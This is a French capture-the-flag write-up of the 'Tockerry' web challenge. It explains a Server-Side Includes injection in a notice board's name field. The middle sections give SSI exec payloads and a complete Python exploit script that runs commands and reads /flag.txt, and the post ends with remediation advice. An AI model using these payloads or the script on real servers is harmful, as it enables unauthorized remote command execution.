---
title: "Hack The Holidays CTF 2026 : Tockerry (Web, Injection SSI)"
description: "Une page .shtml qui exécute les directives glissées dans le nom de l'auteur."
date: 2026-12-28 19:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, ssi, command-injection, rce]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection Server-Side Includes (RCE) |
| **Difficulté** | Easy |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{7c9339a0ac95a03c4ebd999816dd59af}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Injection Server-Side Includes menant à l'exécution de commande

**Présentation.** Tockerry est le panneau d'affichage public d'un centre communautaire : les habitants postent des annonces (titre, message, nom). Quand un site sert des pages avec l'extension `.shtml`, un indice majeur apparaît : les Server-Side Includes (SSI) sont probablement activés. Les SSI sont de petites directives HTML interprétées par le serveur, et si une entrée utilisateur y est injectée, on obtient une exécution de commande.

**Reconnaissance.** On poste une annonce via `POST /post.php` (champs `title`, `message`, `name`). La page de l'annonce est servie en `.shtml` (ex. `/notices/n-xxxx.shtml`) et affiche « Posted by `<name>` ». Le champ `name` est donc réinséré dans une page SSI.

![Pages .shtml et champ name](/assets/img/posts/hack-the-holidays-2026/tockerry/fig1_recon.png){: .shadow .rounded-10 }

L'extension `.shtml` est le signal : le serveur (Apache `mod_include` ou équivalent) analyse la page à la recherche de directives SSI avant de l'envoyer. Si `name` n'est pas filtré, on peut y glisser une directive.

**La vulnérabilité : injection SSI.** Les directives SSI ont la forme de commentaires HTML spéciaux :

```
<!--#echo var="DATE_LOCAL" -->
<!--#include file="..." -->
<!--#exec cmd="..." -->     <-- execute une commande shell
```

On soumet donc comme nom :

```
<!--#exec cmd="id" -->
```

La page de l'annonce affiche alors, à la place du nom, le résultat de la commande `id` : l'exécution côté serveur est confirmée. C'est une injection SSI (CWE-97 : Server-Side Includes Injection), qui équivaut à une exécution de commande à distance.

**Exploitation : lire le flag.** Il suffit de remplacer la commande par la lecture du flag :

```
name = <!--#exec cmd="cat /flag.txt" -->
```

La byline « Posted by ... » affiche alors le contenu de `/flag.txt`.

![Injection SSI -> flag](/assets/img/posts/hack-the-holidays-2026/tockerry/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{7c9339a0ac95a03c4ebd999816dd59af}`

### Exploit final (script A vers Z)

`exploit.py` poste une annonce dont le champ `name` contient `<!--#exec cmd="..." -->`, suit la redirection vers la page `.shtml`, puis lit la sortie dans la byline « Posted by ». Il prouve l'exécution (`id`) puis lit `/flag.txt`.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Tockerry" (Hack The Holiday's 2026, EASY)
------------------------------------------------------------------
Panneau d'affichage de village. Les annonces sont rendues dans des pages
.shtml (Server-Side Includes actives). Le champ `name` ("Posted by ...") est
inclus dans la page SANS filtrage -> INJECTION SSI : une directive
<!--#exec cmd="..." --> est executee par le serveur. On lit /flag.txt via
<!--#exec cmd="cat /flag.txt" -->, dont la sortie remplace "Posted by".

Usage : python exploit.py https://<instance>...
"""
import sys, re, html, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def run(cmd, title="probe"):
    name = f'<!--#exec cmd="{cmd}" -->'
    r = requests.post(BASE + "/post.php",
                      data={"title": title, "message": "x", "name": name},
                      allow_redirects=False, timeout=30)
    loc = r.headers.get("Location")
    if not loc:
        return f"(pas de redirection : {r.status_code})"
    page = requests.get(BASE + loc, timeout=30).text
    i = page.find("Posted by ")
    if i < 0:
        return "(byline introuvable)"
    out = page[i + len("Posted by "):page.find("</p>", i)]
    return html.unescape(out).strip()

def main():
    print("[*] id   :", run("id"))
    print("[*] ls /  :", run("ls -la /")[:200])
    out = run("cat /flag.txt")
    m = re.search(r"WEBVERSE\{[^}]+\}", out)
    print("\n[+] FLAG :", m.group(0) if m else out)

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Les annonces sont rendues dans des pages `.shtml` où les Server-Side Includes sont actifs. Le champ `name` d'une annonce est réinséré dans la page SSI sans filtrage et affiché dans « Posted by ... ». On soumet donc un nom contenant la directive `<!--#exec cmd="id" -->`, que le serveur exécute avant d'envoyer la page : la byline affiche la sortie de la commande. On remplace alors `id` par `cat /flag.txt` et le flag apparaît dans la byline.

**La logique derrière le challenge.** C'est une injection SSI (CWE-97), cousine des injections de template et de commande. La cause racine est double : les SSI sont activés et autorisent la directive dangereuse `#exec` (exécution de commandes), et une entrée utilisateur (`name`) est insérée dans une page analysée par le moteur SSI sans échappement. Le serveur ne distingue alors plus le contenu « données » de l'annonce des « directives » qu'il doit exécuter, exactement le même défaut conceptuel que SQLi (données vs code). Une extension `.shtml` et un champ réaffiché suffisent à transformer un panneau d'affichage anodin en exécution de commandes.

**Comment corriger les failles.** La correction la plus sûre est de ne pas utiliser les SSI pour afficher du contenu utilisateur : générer les pages avec un gabarit qui échappe systématiquement les entrées. Si les SSI doivent rester, désactiver `#exec` (directive Apache `Options +IncludesNOEXEC` au lieu de `+Includes`), ce qui interdit l'exécution de commandes, et échapper tout caractère de directive (`<`, `>`, et la séquence `<!--#`) dans les champs réaffichés. Plus largement : valider les entrées, servir le contenu utilisateur depuis des fichiers non interprétés (`.html` statique, pas `.shtml`), faire tourner le serveur avec des privilèges minimaux, et ne pas laisser le flag lisible par le process web. En résumé : séparer données et directives, et couper la capacité d'exécution de commandes du moteur d'inclusion.

---

*Challenge résolu par **0xR3v3ng3r***
